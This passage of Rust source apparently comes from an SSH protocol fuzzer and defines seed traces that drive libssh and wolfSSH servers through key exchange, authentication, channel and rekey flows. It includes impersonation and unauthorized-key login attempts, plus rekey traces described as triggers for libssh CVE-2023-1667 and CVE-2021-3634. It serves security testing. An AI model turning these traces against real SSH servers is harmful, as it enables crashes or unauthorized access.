    let shared = term! { fn_ecdh_shared_secret((fn_client_ecdh_privkey), (@server_ecdh_pub)) };

    let our_kexinit = client_kexinit_aesgcm(&term! { fn_placeholder_16bytes });
    let i_c = term! { fn_kexinit_payload((@our_kexinit)) };
    let i_s = term! { fn_kexinit_payload((@server_kexinit)) };
    let exch_hash = term! {
        fn_kex_exchange_hash(
            (fn_puffin_id), (@server_banner_id), (@i_c), (@i_s),
            (@server_hostkey), (fn_client_ecdh_pubkey), (@server_ecdh_pub), (@shared)
        )
    };
    let keys = SealKeys::client(server, &shared, &exch_hash);
    let sid = keys.sid();
    let key_s2c = keys.open_key();
    let iv_s2c = keys.open_iv();

    let svc_req = term! { fn_service_request((fn_ssh_userauth)) };
    // bound to the host key the server presented (its K_S): a mutation swapping it for another
    // (fn_host_*_pubkey_bytes) is the defect UA7 detects, if the server accepts it
    let sig = term! {
        fn_sign_userauth_hostbound_attacker_authorized((fn_userauth_algo_rsa_sha2_256), (@sid), (fn_username_attacker_authorized), (fn_ssh_connection), (fn_client_attacker_authorized_pubkey_blob), (@server_hostkey))
    };
    let auth_req = term! {
        fn_user_auth_request(
            (fn_username_attacker_authorized),
            (fn_ssh_connection),
            (fn_method_publickey_hostbound),
            (fn_publickey_hostbound_auth_data((fn_userauth_algo_rsa_sha2_256), (fn_client_attacker_authorized_pubkey_blob), (@server_hostkey), (fn_userauth_algo_rsa_sha2_256), (@sig)))
        )
    };
    // Channel traffic after auth — also pumps extra progress() iterations, which
    // wolfSSH's single-step accept() needs to finish processing the auth.
    let chan_open = term! {
        fn_channel_open((fn_channel_session), (fn_channel_id_0), (fn_window_size_default), (fn_max_packet_size_default),
                        (fn_empty_bytes_vec))
    };
    // The channel the server confirmed (its sender_channel), read from its decrypted
    // CHANNEL_OPEN_CONFIRMATION: the CHANNEL_REQUEST addresses it (RFC 4254 §5.1).
    let chan = term! { fn_s2c_confirmation_sender_channel(((server, *)/RawSshMessageFlight), (@key_s2c), (@iv_s2c)) };
    let chan_req = term! {
        fn_channel_request((@chan), (fn_channel_exec), (fn_true),
                           (fn_exec_payload((fn_exec_command_userauth))))
    };

    Trace {
        prior_traces: vec![],
        descriptors: vec![AgentDescriptor::from_config(
            server,
            SshDescriptorConfig {
                typ: AgentType::Server,
                try_reuse: false,
                ..Default::default()
            },
        )],
        steps: vec![
            OutputAction::new_step(server),
            InputAction::new_step(server, term! { fn_banner(fn_puffin_banner) }),
            OutputAction::new_step(server), // KEXINIT
            InputAction::new_step(server, term! { fn_packet((@our_kexinit)) }),
            InputAction::new_step(
                server,
                term! { fn_packet((fn_kex_ecdh_init((fn_client_ecdh_pubkey)))) },
            ),
            OutputAction::new_step(server), // KEX_ECDH_REPLY, NEWKEYS
            InputAction::new_step(server, term! { fn_packet((fn_new_keys)) }),
            sealed_step(&keys, &svc_req),
            OutputAction::new_step(server), // SERVICE_ACCEPT
            sealed_step(&keys, &auth_req),
            OutputAction::new_step(server), // USERAUTH_SUCCESS / FAILURE
            sealed_step(&keys, &chan_open),
            OutputAction::new_step(server), // CHANNEL_OPEN_CONFIRMATION
            sealed_step(&keys, &chan_req),
            OutputAction::new_step(server), // CHANNEL_SUCCESS
        ],
        ..Default::default()
    }
}

/// Credential-confusion **impersonation** seed: present userHonest's name but the key of
/// userAttackerAuthorized, with a cryptographically VALID signature by that key over that very
/// request. The stack's signature check passes (the key really signed it), so the only
/// thing standing between the attacker and a session is the (user, key) binding:
/// (userHonest, the attacker's key) is NOT in the allow-list, so a correct server rejects.
/// A stack that authenticates here — or a cross-vendor accept/reject disagreement —
/// is an impersonation finding. This is the headline credential-confusion case.
pub fn seed_client_attacker_impersonate_honest(server: AgentName) -> Trace<SshProtocolTypes> {
    let server_banner_id =
        term! { fn_banner_id(((server, 0)[Some(SshQueryMatcher::Banner)]/RawSshMessage)) };
    let server_kexinit = term! { (server, 0)[None]/SshMessage };
    let server_ecdh_reply_msg = term! { (server, 1)[None]/SshMessage };
    let server_ecdh_reply_raw =
        term! { (server, 0)[Some(SshQueryMatcher::MsgType(31))]/RawSshMessage };
    let server_ecdh_pub = term! { fn_server_ecdh_pubkey((@server_ecdh_reply_msg)) };
    let server_hostkey = term! { fn_server_hostkey_raw((@server_ecdh_reply_raw)) };
    let shared = term! { fn_ecdh_shared_secret((fn_client_ecdh_privkey), (@server_ecdh_pub)) };

    let our_kexinit = client_kexinit_aesgcm(&term! { fn_placeholder_16bytes });
    let i_c = term! { fn_kexinit_payload((@our_kexinit)) };
    let i_s = term! { fn_kexinit_payload((@server_kexinit)) };
    let exch_hash = term! {
        fn_kex_exchange_hash(
            (fn_puffin_id), (@server_banner_id), (@i_c), (@i_s),
            (@server_hostkey), (fn_client_ecdh_pubkey), (@server_ecdh_pub), (@shared)
        )
    };
    let keys = SealKeys::client(server, &shared, &exch_hash);
    let sid = keys.sid();

    let svc_req = term! { fn_service_request((fn_ssh_userauth)) };
    // Valid signature by the attacker's authorized key, but over a request whose username is
    // userHonest. Signature verifies; the (userHonest, attacker's key) pairing is unauthorized.
    let sig = term! {
        fn_sign_userauth_attacker_authorized((fn_userauth_algo_rsa_sha2_256), (@sid), (fn_username_honest), (fn_ssh_connection), (fn_client_attacker_authorized_pubkey_blob))
    };
    let auth_req = term! {
        fn_user_auth_request(
            (fn_username_honest), (fn_ssh_connection), (fn_method_publickey),
            (fn_publickey_auth_data((fn_userauth_algo_rsa_sha2_256), (fn_client_attacker_authorized_pubkey_blob), (fn_userauth_algo_rsa_sha2_256), (@sig)))
        )
    };
    // After a REJECTED auth, pump with SSH_MSG_IGNORE (permitted in any state) so
    // wolfSSH flushes its USERAUTH_FAILURE without hitting "message not allowed
    // before user authentication" (which a channel message would trigger). This
    // keeps the seed differential-clean: both stacks reject identically, so the
    // un-mutated trace is 0-diff and mutations that make one stack ACCEPT the bad
    // pairing surface as a real accept/reject divergence.
    let pump1 = term! { fn_ignore((fn_ssh_bytes_empty)) };
    let pump2 = term! { fn_ignore((fn_ssh_bytes_empty)) };

    Trace {
        prior_traces: vec![],
        descriptors: vec![AgentDescriptor::from_config(
            server,
            SshDescriptorConfig {
                typ: AgentType::Server,
                try_reuse: false,
                ..Default::default()
            },
        )],
        steps: vec![
            OutputAction::new_step(server),
            InputAction::new_step(server, term! { fn_banner(fn_puffin_banner) }),
            OutputAction::new_step(server), // KEXINIT
            InputAction::new_step(server, term! { fn_packet((@our_kexinit)) }),
            InputAction::new_step(
                server,
                term! { fn_packet((fn_kex_ecdh_init((fn_client_ecdh_pubkey)))) },
            ),
            OutputAction::new_step(server), // KEX_ECDH_REPLY, NEWKEYS
            InputAction::new_step(server, term! { fn_packet((fn_new_keys)) }),
            sealed_step(&keys, &svc_req),
            OutputAction::new_step(server), // SERVICE_ACCEPT
            sealed_step(&keys, &auth_req),
            OutputAction::new_step(server), // USERAUTH_SUCCESS / FAILURE
            sealed_step(&keys, &pump1),
            sealed_step(&keys, &pump2),
        ],
        ..Default::default()
    }
}

/// Credential-confusion **unauthorized-key** seed: authenticate as userAttackerUnauthorized with a
/// valid signature by its key. That key is deliberately absent from the allow-list, so a correct
/// server rejects despite the valid signature. A stack that accepts — or a cross-vendor
/// disagreement — is a finding.
pub fn seed_client_attacker_unauthorized_key(server: AgentName) -> Trace<SshProtocolTypes> {
    let server_banner_id =
        term! { fn_banner_id(((server, 0)[Some(SshQueryMatcher::Banner)]/RawSshMessage)) };
    let server_kexinit = term! { (server, 0)[None]/SshMessage };
    let server_ecdh_reply_msg = term! { (server, 1)[None]/SshMessage };
    let server_ecdh_reply_raw =
        term! { (server, 0)[Some(SshQueryMatcher::MsgType(31))]/RawSshMessage };
    let server_ecdh_pub = term! { fn_server_ecdh_pubkey((@server_ecdh_reply_msg)) };
    let server_hostkey = term! { fn_server_hostkey_raw((@server_ecdh_reply_raw)) };
    let shared = term! { fn_ecdh_shared_secret((fn_client_ecdh_privkey), (@server_ecdh_pub)) };

    let our_kexinit = client_kexinit_aesgcm(&term! { fn_placeholder_16bytes });
    let i_c = term! { fn_kexinit_payload((@our_kexinit)) };
    let i_s = term! { fn_kexinit_payload((@server_kexinit)) };
    let exch_hash = term! {
        fn_kex_exchange_hash(
            (fn_puffin_id), (@server_banner_id), (@i_c), (@i_s),
            (@server_hostkey), (fn_client_ecdh_pubkey), (@server_ecdh_pub), (@shared)
        )
    };
    let keys = SealKeys::client(server, &shared, &exch_hash);
    let sid = keys.sid();

    let svc_req = term! { fn_service_request((fn_ssh_userauth)) };
    let sig = term! {
        fn_sign_userauth_attacker_unauthorized((fn_userauth_algo_rsa_sha2_256), (@sid), (fn_username_attacker_unauthorized), (fn_ssh_connection), (fn_client_attacker_unauthorized_pubkey_blob))
    };
    let auth_req = term! {
        fn_user_auth_request(
            (fn_username_attacker_unauthorized), (fn_ssh_connection), (fn_method_publickey),
            (fn_publickey_auth_data((fn_userauth_algo_rsa_sha2_256), (fn_client_attacker_unauthorized_pubkey_blob), (fn_userauth_algo_rsa_sha2_256), (@sig)))
        )
    };
    // Pump with SSH_MSG_IGNORE after the rejected auth (see impersonate seed).
    let pump1 = term! { fn_ignore((fn_ssh_bytes_empty)) };
    let pump2 = term! { fn_ignore((fn_ssh_bytes_empty)) };

    Trace {
        prior_traces: vec![],
        descriptors: vec![AgentDescriptor::from_config(
            server,
            SshDescriptorConfig {
                typ: AgentType::Server,
                try_reuse: false,
                ..Default::default()
            },
        )],
        steps: vec![
            OutputAction::new_step(server),
            InputAction::new_step(server, term! { fn_banner(fn_puffin_banner) }),
            OutputAction::new_step(server), // KEXINIT
            InputAction::new_step(server, term! { fn_packet((@our_kexinit)) }),
            InputAction::new_step(
                server,
                term! { fn_packet((fn_kex_ecdh_init((fn_client_ecdh_pubkey)))) },
            ),
            OutputAction::new_step(server), // KEX_ECDH_REPLY, NEWKEYS
            InputAction::new_step(server, term! { fn_packet((fn_new_keys)) }),
            sealed_step(&keys, &svc_req),
            OutputAction::new_step(server), // SERVICE_ACCEPT
            sealed_step(&keys, &auth_req),
            OutputAction::new_step(server), // USERAUTH_SUCCESS / FAILURE
            sealed_step(&keys, &pump1),
            sealed_step(&keys, &pump2),
        ],
        ..Default::default()
    }
}

/// Session-layer (RFC 4254 connection protocol) seed: authenticate by publickey
/// (userAttackerAuthorized, accepted), open a session channel, then drive the full set of channel
/// messages — WINDOW_ADJUST, DATA, EXTENDED_DATA, EOF, CLOSE. The other seeds stop
/// at channel-open / channel-request; this one exercises libssh's channel data /
/// flow-control / teardown handlers, a large code area no other seed reaches.
/// AES-256-GCM, c2s counter = packet index since NewKeys.
pub fn seed_client_attacker_channel_data(server: AgentName) -> Trace<SshProtocolTypes> {
    let server_banner_id =
        term! { fn_banner_id(((server, 0)[Some(SshQueryMatcher::Banner)]/RawSshMessage)) };
    let server_kexinit = term! { (server, 0)[None]/SshMessage };
    let server_ecdh_reply_msg = term! { (server, 1)[None]/SshMessage };
    let server_ecdh_reply_raw =
        term! { (server, 0)[Some(SshQueryMatcher::MsgType(31))]/RawSshMessage };
    let server_ecdh_pub = term! { fn_server_ecdh_pubkey((@server_ecdh_reply_msg)) };
    let server_hostkey = term! { fn_server_hostkey_raw((@server_ecdh_reply_raw)) };
    let shared = term! { fn_ecdh_shared_secret((fn_client_ecdh_privkey), (@server_ecdh_pub)) };

    let our_kexinit = client_kexinit_aesgcm(&term! { fn_placeholder_16bytes });
    let i_c = term! { fn_kexinit_payload((@our_kexinit)) };
    let i_s = term! { fn_kexinit_payload((@server_kexinit)) };
    let exch_hash = term! {
        fn_kex_exchange_hash(
            (fn_puffin_id), (@server_banner_id), (@i_c), (@i_s),
            (@server_hostkey), (fn_client_ecdh_pubkey), (@server_ecdh_pub), (@shared)
        )
    };
    let keys = SealKeys::client(server, &shared, &exch_hash);
    let sid = keys.sid();
    let key_s2c = keys.open_key();
    let iv_s2c = keys.open_iv();

    let svc_req = term! { fn_service_request((fn_ssh_userauth)) };
    let sig = term! {
        fn_sign_userauth_attacker_authorized((fn_userauth_algo_rsa_sha2_256), (@sid), (fn_username_attacker_authorized), (fn_ssh_connection), (fn_client_attacker_authorized_pubkey_blob))
    };
    let auth_req = term! {
        fn_user_auth_request(
            (fn_username_attacker_authorized), (fn_ssh_connection), (fn_method_publickey),
            (fn_publickey_auth_data((fn_userauth_algo_rsa_sha2_256), (fn_client_attacker_authorized_pubkey_blob), (fn_userauth_algo_rsa_sha2_256), (@sig)))
        )
    };
    let chan_open = term! {
        fn_channel_open((fn_channel_session), (fn_channel_id_0), (fn_window_size_default), (fn_max_packet_size_default),
                        (fn_empty_bytes_vec))
    };
    // s2c key/iv (to DECRYPT the server's output) + the channel number THIS server
    // assigned. libssh and wolfSSH pick different channel numbers, so the client
    // reads each stack's real number from its CHANNEL_OPEN_CONFIRMATION and
    // addresses subsequent channel traffic to it — otherwise the traffic hits a
    // channel the stack doesn't own and is silently dropped (a hard-coded
    // recipient_channel = 0 is only routed by the stack that happened to pick 0).
    // The query resolves per-PUT in the differential, so the SAME trace routes to
    // libssh's channel on the libssh run and wolfSSH's on the wolfSSH run.
    let chan = term! { fn_s2c_confirmation_sender_channel(((server, *)/RawSshMessageFlight), (@key_s2c), (@iv_s2c)) };

    // Connection-protocol traffic on the server-assigned channel (see `chan`).
    let win_adjust = term! { fn_channel_window_adjust((@chan), (fn_u32_0x10000)) };
    // Mutable byte payload (fn_ssh_bytes over a Vec<u8> leaf): bit-level havoc
    // grows/shrinks/flips the bytes and the DY mutator can swap the leaf — the
    // entry point for fuzzing the peer's post-auth channel-data parser.
    let chan_data = term! { fn_channel_data((@chan), (fn_ssh_bytes((fn_channel_payload)))) };
    let chan_ext_data = term! {
        fn_channel_extended_data((@chan), (fn_extended_data_stderr), (fn_ssh_bytes((fn_channel_payload))))
    };
    let chan_eof = term! { fn_channel_eof((@chan)) };
    let chan_close = term! { fn_channel_close((@chan)) };

    Trace {
        prior_traces: vec![],
        descriptors: vec![AgentDescriptor::from_config(
            server,
            SshDescriptorConfig {
                typ: AgentType::Server,
                try_reuse: false,
                ..Default::default()
            },
        )],
        steps: vec![
            OutputAction::new_step(server),
            InputAction::new_step(server, term! { fn_banner(fn_puffin_banner) }),
            OutputAction::new_step(server), // KEXINIT
            InputAction::new_step(server, term! { fn_packet((@our_kexinit)) }),
            InputAction::new_step(
                server,
                term! { fn_packet((fn_kex_ecdh_init((fn_client_ecdh_pubkey)))) },
            ),
            OutputAction::new_step(server), // KEX_ECDH_REPLY, NEWKEYS
            InputAction::new_step(server, term! { fn_packet((fn_new_keys)) }),
            sealed_step(&keys, &svc_req),
            OutputAction::new_step(server), // SERVICE_ACCEPT
            sealed_step(&keys, &auth_req),
            OutputAction::new_step(server), // USERAUTH_SUCCESS / FAILURE
            sealed_step(&keys, &chan_open),
            OutputAction::new_step(server), // CHANNEL_OPEN_CONFIRMATION
            sealed_step(&keys, &win_adjust),
            sealed_step(&keys, &chan_data),
            sealed_step(&keys, &chan_ext_data),
            sealed_step(&keys, &chan_eof),
            sealed_step(&keys, &chan_close),
            OutputAction::new_step(server), // CHANNEL_CLOSE
        ],
        ..Default::default()
    }
}

/// Session-requests seed: after publickey login, drive several
/// request/response round-trips on ONE session, each answered by its own s2c
/// flight — instead of a single post-auth burst:
///
///   1. `CHANNEL_OPEN` session → `CHANNEL_OPEN_CONFIRMATION` (its `sender_channel` is read back and
///      addresses every later channel message)
///   2. `CHANNEL_REQUEST` exec, want_reply → `CHANNEL_SUCCESS`
///   3. `GLOBAL_REQUEST` with an unknown name, want_reply → `REQUEST_FAILURE` (RFC 4254 §4: an
///      unrecognised want_reply request MUST be refused)
///   4. `CHANNEL_EOF` → the server's own `CHANNEL_EOF`
///   5. `CHANNEL_CLOSE` → the server's `CHANNEL_CLOSE`
///
/// No `CHANNEL_DATA` round-trip: plain data has no reply common to both stacks.
/// libssh credits the window (`WINDOW_ADJUST`) as soon as the harness consumes
/// the data, while wolfSSH only adjusts once its channel input buffer is over half
/// full or the window hits 0 (`_UpdateChannelWindow`) — a benign flow-control
/// policy difference, not a harness artifact. (`seed_client_attacker_channel_data`
/// is 0-diff because its EXTENDED_DATA makes wolfSSH adjust immediately too.)
///
/// Every c2s packet counter is the `fn_u32_auto` sentinel (renumbered to its wire
/// position by `preprocess_trace`), so step-deleting / reordering mutations keep
/// the GCM nonces valid: the mutator can drop, repeat or reorder whole
/// round-trips (e.g. a channel request before the open or after the close)
/// and the server still decrypts and PROCESSES them. One session channel only:
/// the libssh server harness accepts a single session channel, so a second one
/// would diverge on a harness choice, not a library difference.
/// AES-256-GCM; publickey login as userAttackerAuthorized.
pub fn seed_client_attacker_session_requests(server: AgentName) -> Trace<SshProtocolTypes> {
    let server_banner_id =
        term! { fn_banner_id(((server, 0)[Some(SshQueryMatcher::Banner)]/RawSshMessage)) };
    let server_kexinit = term! { (server, 0)[None]/SshMessage };
    let server_ecdh_reply_msg = term! { (server, 1)[None]/SshMessage };
    let server_ecdh_reply_raw =
        term! { (server, 0)[Some(SshQueryMatcher::MsgType(31))]/RawSshMessage };
    let server_ecdh_pub = term! { fn_server_ecdh_pubkey((@server_ecdh_reply_msg)) };
    let server_hostkey = term! { fn_server_hostkey_raw((@server_ecdh_reply_raw)) };
    let shared = term! { fn_ecdh_shared_secret((fn_client_ecdh_privkey), (@server_ecdh_pub)) };

    let our_kexinit = client_kexinit_aesgcm(&term! { fn_placeholder_16bytes });
    let i_c = term! { fn_kexinit_payload((@our_kexinit)) };
    let i_s = term! { fn_kexinit_payload((@server_kexinit)) };
    let exch_hash = term! {
        fn_kex_exchange_hash(
            (fn_puffin_id), (@server_banner_id), (@i_c), (@i_s),
            (@server_hostkey), (fn_client_ecdh_pubkey), (@server_ecdh_pub), (@shared)
        )
    };
    let keys = SealKeys::client(server, &shared, &exch_hash);
    let sid = keys.sid();
    let key_s2c = keys.open_key();
    let iv_s2c = keys.open_iv();

    let svc_req = term! { fn_service_request((fn_ssh_userauth)) };
    let sig = term! {
        fn_sign_userauth_attacker_authorized((fn_userauth_algo_rsa_sha2_256), (@sid), (fn_username_attacker_authorized), (fn_ssh_connection), (fn_client_attacker_authorized_pubkey_blob))
    };
    let auth_req = term! {
        fn_user_auth_request(
            (fn_username_attacker_authorized), (fn_ssh_connection), (fn_method_publickey),
            (fn_publickey_auth_data((fn_userauth_algo_rsa_sha2_256), (fn_client_attacker_authorized_pubkey_blob), (fn_userauth_algo_rsa_sha2_256), (@sig)))
        )
    };
    // Round-trip 1: open the session channel.
    let chan_open = term! {
        fn_channel_open((fn_channel_session), (fn_channel_id_0), (fn_window_size_default), (fn_max_packet_size_default),
                        (fn_empty_bytes_vec))
    };
    // The channel number THIS server assigned, read from its decrypted
    // CHANNEL_OPEN_CONFIRMATION (per-PUT in the differential; see
    // `seed_client_attacker_channel_data`).
    let chan = term! { fn_s2c_confirmation_sender_channel(((server, *)/RawSshMessageFlight), (@key_s2c), (@iv_s2c)) };

    // Round-trip 2: exec request on that channel, want_reply.
    let chan_exec = term! {
        fn_channel_request((@chan), (fn_channel_exec), (fn_true),
                           (fn_exec_payload((fn_exec_command_userauth))))
    };
    // Round-trip 3: a connection-level request no stack recognises.
    let unknown_req = term! {
        fn_global_request((fn_request_unknown), (fn_true), (fn_empty_bytes_vec))
    };
    // Round-trips 4-5: a bidirectional EOF / CLOSE teardown.
    let chan_eof = term! { fn_channel_eof((@chan)) };
    let chan_close = term! { fn_channel_close((@chan)) };

    Trace {
        prior_traces: vec![],
        descriptors: vec![AgentDescriptor::from_config(
            server,
            SshDescriptorConfig {
                typ: AgentType::Server,
                try_reuse: false,
                ..Default::default()
            },
        )],
        steps: vec![
            OutputAction::new_step(server),
            InputAction::new_step(server, term! { fn_banner(fn_puffin_banner) }),
            OutputAction::new_step(server), // KEXINIT
            InputAction::new_step(server, term! { fn_packet((@our_kexinit)) }),
            InputAction::new_step(
                server,
                term! { fn_packet((fn_kex_ecdh_init((fn_client_ecdh_pubkey)))) },
            ),
            OutputAction::new_step(server), // KEX_ECDH_REPLY, NEWKEYS
            InputAction::new_step(server, term! { fn_packet((fn_new_keys)) }),
            sealed_step(&keys, &svc_req),
            OutputAction::new_step(server), // SERVICE_ACCEPT
            sealed_step(&keys, &auth_req),
            OutputAction::new_step(server), // USERAUTH_SUCCESS / FAILURE
            sealed_step(&keys, &chan_open),
            OutputAction::new_step(server), // CHANNEL_OPEN_CONFIRMATION
            sealed_step(&keys, &chan_exec),
            OutputAction::new_step(server), // CHANNEL_SUCCESS, command output
            sealed_step(&keys, &unknown_req),
            OutputAction::new_step(server), // REQUEST_FAILURE
            sealed_step(&keys, &chan_eof),
            OutputAction::new_step(server), // the server's own CHANNEL_EOF
            sealed_step(&keys, &chan_close),
            OutputAction::new_step(server), // CHANNEL_CLOSE
        ],
        ..Default::default()
    }
}

/// Rekey seed: complete the first key exchange, then drive a **client-initiated
/// rekey** (RFC 4253 §9) by sending — encrypted under the first set of keys — a
/// second KEXINIT, a second ECDH_INIT (reusing our ephemeral), and a second
/// NEWKEYS. This exercises the server's re-KEX state machine while a session is
/// already established: KEXINIT dispatch mid-session, rekey entry, a second ECDH,
/// and the second NEWKEYS key switch — a large code path no handshake-only seed
/// reaches, and the area where strict-kex re-arming / Terrapin-class issues live.
/// We don't send post-rekey traffic (that would need the re-derived keys), so the
/// whole rekey handshake rides on the first keys, which is correct: KEXINIT2 /
/// ECDH_INIT2 / NEWKEYS2 are all sent under the old cipher (NEWKEYS2 is the last
/// packet before the switch). AES-256-GCM, c2s counter = packet index since the
/// first NewKeys.
pub fn seed_client_attacker_rekey(server: AgentName) -> Trace<SshProtocolTypes> {
    seed_client_attacker_rekey_impl(server, false, term! { fn_algo_curve25519_sha256 })
}

/// [`seed_client_attacker_rekey`] whose rekey KEXINIT announces a guessed KEX packet
/// (`first_kex_packet_follows = 1`, RFC 4253 §7.1) — the CVE-2023-1667 witness: a libssh server
/// <= 0.10.4 tracks KEXINIT state only by the presence of the methods fields and, on this
/// post-auth rekey, dereferences a NULL kex-methods pointer. The flag is the `fn_kex_init`
/// argument every KEXINIT already has, so the fuzzer reaches it by flipping one `fn_false`.
pub fn seed_client_attacker_rekey_guess(server: AgentName) -> Trace<SshProtocolTypes> {
    seed_client_attacker_rekey_impl(server, true, term! { fn_algo_curve25519_sha256 })
}

/// [`seed_client_attacker_rekey`] whose rekey KEXINIT offers `diffie-hellman-group16-sha512`
/// instead of curve25519 — nothing else changes: the CVE-2021-3634 witness. The server re-keys
/// to a 64-byte digest while the session id stays the 32-byte one of the first (curve25519) KEX;
/// libssh < 0.9.6 then copies the session id with the new digest length in
/// `ssh_packet_set_newkeys` (heap over-read). The rekey ECDH_INIT is kept: as a KEXDH_INIT it
/// carries the 32-byte public key as `e`, an in-range group16 value.
pub fn seed_client_attacker_rekey_dh_group16(server: AgentName) -> Trace<SshProtocolTypes> {
    seed_client_attacker_rekey_impl(server, false, term! { fn_algo_dh_group16_sha512 })
}

fn seed_client_attacker_rekey_impl(
    server: AgentName,
    first_kex_follows: bool,
    rekey_kex: Term<SshProtocolTypes>,
) -> Trace<SshProtocolTypes> {
    // `false` keeps the honest seed byte-identical to its earlier form.
    let first_kex_follows = if first_kex_follows {
        term! { fn_true }
    } else {
        term! { fn_false }
    };
    let server_banner_id =
        term! { fn_banner_id(((server, 0)[Some(SshQueryMatcher::Banner)]/RawSshMessage)) };
    let server_kexinit = term! { (server, 0)[None]/SshMessage };
    let server_ecdh_reply_msg = term! { (server, 1)[None]/SshMessage };
    let server_ecdh_reply_raw =
        term! { (server, 0)[Some(SshQueryMatcher::MsgType(31))]/RawSshMessage };
    let server_ecdh_pub = term! { fn_server_ecdh_pubkey((@server_ecdh_reply_msg)) };
    let server_hostkey = term! { fn_server_hostkey_raw((@server_ecdh_reply_raw)) };
    let shared = term! { fn_ecdh_shared_secret((fn_client_ecdh_privkey), (@server_ecdh_pub)) };

    let our_kexinit = client_kexinit_aesgcm(&term! { fn_placeholder_16bytes });
    let i_c = term! { fn_kexinit_payload((@our_kexinit)) };
    let i_s = term! { fn_kexinit_payload((@server_kexinit)) };
    let exch_hash = term! {
        fn_kex_exchange_hash(
            (fn_puffin_id), (@server_banner_id), (@i_c), (@i_s),
            (@server_hostkey), (fn_client_ecdh_pubkey), (@server_ecdh_pub), (@shared)
        )
    };
    let keys = SealKeys::client(server, &shared, &exch_hash);
    let sid = keys.sid();

    // libssh's packet filter only permits a rekey KEXINIT once the connection is
    // established, so authenticate first (publickey, userAttackerAuthorized; counters 0,1).
    let svc_req = term! { fn_service_request((fn_ssh_userauth)) };
    let sig = term! {
        fn_sign_userauth_attacker_authorized((fn_userauth_algo_rsa_sha2_256), (@sid), (fn_username_attacker_authorized), (fn_ssh_connection), (fn_client_attacker_authorized_pubkey_blob))
    };
    let auth_req = term! {
        fn_user_auth_request(
            (fn_username_attacker_authorized), (fn_ssh_connection), (fn_method_publickey),
            (fn_publickey_auth_data((fn_userauth_algo_rsa_sha2_256), (fn_client_attacker_authorized_pubkey_blob), (fn_userauth_algo_rsa_sha2_256), (@sig)))
        )
    };

    // Rekey handshake, encrypted under the first keys (c2s counters 2,3,4). The
    // rekey KEXINIT is synthesized bottom-up from algorithm-name atoms (like
    // every seed's first KEXINIT, `client_kexinit_aesgcm`) so its name-lists are mutable
    // sub-terms: this exposes the server's *re-KEX* negotiation to downgrade /
    // strict-kex-rearm / Terrapin-class mutations mid-session, a code path a
    // fixed rekey KEXINIT cannot reach. The clean algorithm set matches the
    // first handshake so the rekey still completes on an un-mutated run.
    //
    // NOTE: sending post-rekey *traffic* (encrypted under the re-derived keys, to
    // prove the switch took) would require the server's SECOND KexEcdhReply — but
    // that is s2c-encrypted and only flushed when the server processes rekey_newkeys,
    // the same flush/decryption wall documented for the channel-number query. So
    // this seed drives the re-KEX handshake but stops at rekey_newkeys.
    let rekey_kexinit = term! {
        fn_kex_init(
            (fn_cookie_zeros),
            (fn_kex_algos((fn_namelist_1((@rekey_kex))))),
            (fn_sig_schemes((fn_namelist_append((fn_namelist_1((fn_algo_rsa_sha2_512))), (fn_algo_rsa_sha2_256))))),
            (fn_enc_algos((fn_namelist_1((fn_algo_aes256_gcm))))),
            (fn_enc_algos((fn_namelist_1((fn_algo_aes256_gcm))))),
            (fn_mac_algos((fn_namelist_1((fn_algo_hmac_sha2_256))))),
            (fn_mac_algos((fn_namelist_1((fn_algo_hmac_sha2_256))))),
            (fn_comp_algos((fn_namelist_1((fn_algo_none))))),
            (fn_comp_algos((fn_namelist_1((fn_algo_none))))),
            (fn_namelist_empty),
            (fn_namelist_empty),
            (@first_kex_follows)
        )
    };
    let rekey_ecdh_init = term! { fn_kex_ecdh_init((fn_client_ecdh_pubkey)) };
    let rekey_newkeys = term! { fn_new_keys };

    Trace {
        prior_traces: vec![],
        descriptors: vec![AgentDescriptor::from_config(
            server,
            SshDescriptorConfig {
                typ: AgentType::Server,
                try_reuse: false,
                ..Default::default()
            },
        )],
        steps: vec![
            OutputAction::new_step(server),
            InputAction::new_step(server, term! { fn_banner(fn_puffin_banner) }),
            OutputAction::new_step(server), // KEXINIT
            InputAction::new_step(server, term! { fn_packet((@our_kexinit)) }),
            InputAction::new_step(
                server,
                term! { fn_packet((fn_kex_ecdh_init((fn_client_ecdh_pubkey)))) },
            ),
            OutputAction::new_step(server), // KEX_ECDH_REPLY, NEWKEYS
            InputAction::new_step(server, term! { fn_packet((fn_new_keys)) }),
            sealed_step(&keys, &svc_req),
            OutputAction::new_step(server), // SERVICE_ACCEPT
            sealed_step(&keys, &auth_req),
            OutputAction::new_step(server), // USERAUTH_SUCCESS / FAILURE
            sealed_step(&keys, &rekey_kexinit),
            OutputAction::new_step(server), // KEXINIT
            sealed_step(&keys, &rekey_ecdh_init),
            OutputAction::new_step(server), // KEX_ECDH_REPLY, NEWKEYS
            sealed_step(&keys, &rekey_newkeys),
        ],
        ..Default::default()
    }
}

/// Publickey "query, then sign" (RFC 4252 §7), the flow real clients use: first a
/// USERAUTH_REQUEST WITHOUT signature asking whether the attacker's authorized key is acceptable;
/// the server answers USERAUTH_PK_OK echoing the algorithm and key blob; the client
/// then signs for exactly the blob the server echoed (read back from the
/// decrypted s2c stream with `fn_decrypted_message` + `fn_pk_ok_blob`) and sends
/// the signed request. A mutated PK_OK or query therefore changes what gets
/// signed. Then a session channel is opened. AES-256-GCM, all counters auto.
pub fn seed_client_attacker_pubkey_query(server: AgentName) -> Trace<SshProtocolTypes> {
    let server_banner_id =
        term! { fn_banner_id(((server, 0)[Some(SshQueryMatcher::Banner)]/RawSshMessage)) };
    let server_kexinit = term! { (server, 0)[None]/SshMessage };
    let server_ecdh_reply_msg = term! { (server, 1)[None]/SshMessage };
    let server_ecdh_reply_raw =
        term! { (server, 0)[Some(SshQueryMatcher::MsgType(31))]/RawSshMessage };
    let server_ecdh_pub = term! { fn_server_ecdh_pubkey((@server_ecdh_reply_msg)) };
    let server_hostkey = term! { fn_server_hostkey_raw((@server_ecdh_reply_raw)) };
    let shared = term! { fn_ecdh_shared_secret((fn_client_ecdh_privkey), (@server_ecdh_pub)) };

    let our_kexinit = client_kexinit_aesgcm(&term! { fn_placeholder_16bytes });
    let i_c = term! { fn_kexinit_payload((@our_kexinit)) };
    let i_s = term! { fn_kexinit_payload((@server_kexinit)) };
    let exch_hash = term! {
        fn_kex_exchange_hash(
            (fn_puffin_id), (@server_banner_id), (@i_c), (@i_s),
            (@server_hostkey), (fn_client_ecdh_pubkey), (@server_ecdh_pub), (@shared)
        )
    };
    let keys = SealKeys::client(server, &shared, &exch_hash);
    let sid = keys.sid();
    let key_s2c = keys.open_key();
    let iv_s2c = keys.open_iv();

    let svc_req = term! { fn_service_request((fn_ssh_userauth)) };
